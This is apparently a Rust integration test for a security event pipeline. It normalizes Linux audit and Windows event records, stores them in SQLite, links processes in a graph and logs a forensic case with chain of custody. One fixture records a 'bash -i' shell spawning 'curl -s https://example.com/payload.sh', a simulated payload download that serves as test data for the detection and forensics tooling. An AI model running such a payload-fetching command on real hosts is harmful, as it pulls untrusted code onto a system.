use sentinel_events::*;
use sentinel_graph::{EntityType, GraphEdge, GraphEngine, GraphNode, RelationshipType};
use sentinel_normalization::Normalizer;
use sentinel_storage::SqliteStore;
use serde_json::json;
use uuid::Uuid;

#[test]
fn test_full_roundtrip_ingest_normalize_store_graph() {
    // 1. Normalize raw events
    let normalizer = Normalizer::new();

    let raw_parent = json!({
        "type": "EXECVE",
        "hostname": "web-01",
        "timestamp": "2024-03-15T14:00:00Z",
        "pid": 1234,
        "ppid": 1,
        "uid": 1000,
        "exe": "/usr/bin/bash",
        "cmdline": "bash -i"
    });

    let raw_child = json!({
        "type": "EXECVE",
        "hostname": "web-01",
        "timestamp": "2024-03-15T14:00:05Z",
        "pid": 1235,
        "ppid": 1234,
        "uid": 1000,
        "exe": "/usr/bin/curl",
        "cmdline": "curl -s https://example.com/payload.sh"
    });

    let parent_event = normalizer
        .normalize(&raw_parent, &SourceType::LinuxAudit)
        .unwrap();
    let child_event = normalizer
        .normalize(&raw_child, &SourceType::LinuxAudit)
        .unwrap();

    assert_eq!(parent_event.event_class, EventClass::Process);
    assert_eq!(child_event.event_class, EventClass::Process);

    // 2. Store in SQLite
    let store = SqliteStore::in_memory().unwrap();

    store.insert_event(&parent_event).unwrap();
    store.insert_event(&child_event).unwrap();

    assert_eq!(store.event_count().unwrap(), 2);

    // Retrieve and verify
    let retrieved = store.get_event(&parent_event.event_id).unwrap();
    assert_eq!(retrieved.host.hostname, "web-01");
    assert_eq!(retrieved.event_class, EventClass::Process);

    // 3. Query by time range
    let events = store
        .query_events_by_time("2024-03-15T13:00:00Z", "2024-03-15T15:00:00Z", 100)
        .unwrap();
    assert_eq!(events.len(), 2);

    // 4. Query by host
    let host_events = store.query_events_by_host("web-01", 100).unwrap();
    assert_eq!(host_events.len(), 2);

    // 5. Build graph relationships
    let mut graph = GraphEngine::new();

    let parent_node = GraphNode::new(
        EntityType::Process,
        parent_event.event_id,
        "bash".to_string(),
    );
    let child_node = GraphNode::new(
        EntityType::Process,
        child_event.event_id,
        "curl".to_string(),
    );
    let host_node = GraphNode::new(EntityType::Asset, Uuid::new_v4(), "web-01".to_string());

    let parent_id = parent_node.node_id;
    let child_id = child_node.node_id;
    let host_id = host_node.node_id;

    graph.add_node(parent_node).unwrap();
    graph.add_node(child_node).unwrap();
    graph.add_node(host_node).unwrap();

    graph
        .add_edge(
            &parent_id,
            &child_id,
            GraphEdge::new(RelationshipType::Spawns).causal(),
        )
        .unwrap();
    graph
        .add_edge(
            &host_id,
            &parent_id,
            GraphEdge::new(RelationshipType::HostsProcess),
        )
        .unwrap();
    graph
        .add_edge(
            &host_id,
            &child_id,
            GraphEdge::new(RelationshipType::HostsProcess),
        )
        .unwrap();

    assert_eq!(graph.node_count(), 3);
    assert_eq!(graph.edge_count(), 3);

    // 6. Verify graph traversal
    let children = graph.children(&parent_id).unwrap();
    assert_eq!(children.len(), 1);
    assert_eq!(children[0].display_label, "curl");

    let traversal = graph.traverse(&host_id, 2).unwrap();
    assert_eq!(traversal.nodes.len(), 3);

    // 7. Create evidence and case
    store
        .create_case(
            &Uuid::new_v4(),
            "Suspicious download activity",
            "curl downloading payload from external host",
            "analyst1",
        )
        .unwrap();

    let evidence_id = Uuid::new_v4();
    store
        .insert_evidence(
            &evidence_id,
            "process_capture",
            "abc123hash",
            "/evidence/web-01/proc-1235",
            "analyst1",
        )
        .unwrap();

    store
        .append_custody_entry(&evidence_id, "collected", "analyst1")
        .unwrap();

    // 8. Verify the full roundtrip is coherent
    let all_events = store.query_events_by_host("web-01", 100).unwrap();
    assert_eq!(all_events.len(), 2);

    let processes = graph.nodes_by_type(&EntityType::Process);
    assert_eq!(processes.len(), 2);

    let assets = graph.nodes_by_type(&EntityType::Asset);
    assert_eq!(assets.len(), 1);
}

#[test]
fn test_windows_evtx_roundtrip() {
    let normalizer = Normalizer::new();

    let events_raw = vec![
        json!({"EventID": 4688, "Computer": "DC-01", "TimeCreated": "2024-03-15T14:30:00Z", "User": "CORP\\admin", "Channel": "Security"}),
        json!({"EventID": 4624, "Computer": "DC-01", "TimeCreated": "2024-03-15T14:30:05Z", "User": "CORP\\admin", "Channel": "Security"}),
        json!({"EventID": 5156, "Computer": "DC-01", "TimeCreated": "2024-03-15T14:30:10Z", "User": "CORP\\admin", "Channel": "Security"}),
    ];

    let store = SqliteStore::in_memory().unwrap();

    for raw in &events_raw {
        let event = normalizer.normalize(raw, &SourceType::WindowsEvtx).unwrap();
        store.insert_event(&event).unwrap();
    }

    assert_eq!(store.event_count().unwrap(), 3);

    let dc_events = store.query_events_by_host("DC-01", 100).unwrap();
    assert_eq!(dc_events.len(), 3);
}
